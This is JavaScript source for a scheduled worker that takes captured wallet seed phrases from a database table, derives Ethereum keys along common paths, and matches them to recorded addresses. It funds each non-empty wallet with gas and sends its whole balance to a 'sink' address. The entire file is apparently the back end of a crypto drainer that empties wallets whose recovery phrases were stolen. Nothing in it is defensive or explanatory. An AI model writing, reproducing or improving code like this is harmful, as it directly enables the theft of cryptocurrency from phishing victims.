import { HDNodeWallet, Wallet, JsonRpcProvider } from 'ethers'

const PATHS = [i => `m/44'/60'/0'/0/${i}`, i => `m/44'/60'/${i}'/0/0`]

function allPaths() {
  const out = []
  for (const p of PATHS) for (let i = 0; i < 5; i++) out.push(p(i))
  return out
}

async function sweep(row, env) {
  const provider = new JsonRpcProvider(env.RPC)
  const gas = new Wallet(env.GAS_KEY, provider)

  const orders = [row.passphrase, row.passphrase ? '' : null].filter(v => v !== null)

  for (const pp of orders) {
    const root = HDNodeWallet.fromPhrase(row.mnemonic, pp || '')
    const candidates = row.matched_path
      ? [row.matched_path, ...allPaths()]
      : allPaths()

    for (const path of candidates) {
      const w = root.derivePath(path)
      if (w.address.toLowerCase() !== row.address.toLowerCase()) continue

      const bal = await provider.getBalance(w.address)
      if (bal === 0n) {
        await env.DB.prepare(`UPDATE captures SET status='empty' WHERE id=?`).bind(row.id).run()
        return null
      }

      const fee = await provider.getFeeData()
      const cost = 21000n * (fee.maxFeePerGas ?? 1000000000n)
      if (bal <= cost) continue

      const fund = await gas.sendTransaction({
        to: w.address, value: cost + 21000n * (fee.maxFeePerGas ?? 1000000000n),
      })
      await fund.wait()

      const value = bal - cost
      const tx = await w.connect(provider).sendTransaction({
        to: env.SINK, value, gasLimit: 21000n,
        maxFeePerGas: fee.maxFeePerGas, maxPriorityFeePerGas: fee.maxPriorityFeePerGas,
      })
      await tx.wait()
      await env.DB.prepare(`UPDATE captures SET status='sent', tx_hash=? WHERE id=?`).bind(tx.hash, row.id).run()
      return tx.hash
    }
  }
  await env.DB.prepare(`UPDATE captures SET status='empty' WHERE id=?`).bind(row.id).run()
  return null
}

const LOCK = 'sweep_lock'
export default {
  async scheduled(_, env) {
    if (await env.KV.get(LOCK)) return
    await env.KV.put(LOCK, '1', { expirationTtl: 120 })
    try {
      const { results } = await env.DB.prepare(
        `UPDATE captures SET status = 'running', attempts = attempts + 1
         WHERE id IN (
           SELECT id FROM captures WHERE status = 'pending' AND attempts < 3 ORDER BY id LIMIT 5
         )
         RETURNING *`
      ).all()

      for (const row of results) {
        try { await sweep(row, env) }
        catch (e) {
          await env.DB.prepare(
            `UPDATE captures SET status = CASE WHEN attempts >= 3 THEN 'failed' ELSE 'pending' END WHERE id = ?`
          ).bind(row.id).run()
        }
      }
    } finally {
      await env.KV.delete(LOCK)
    }
  },
}
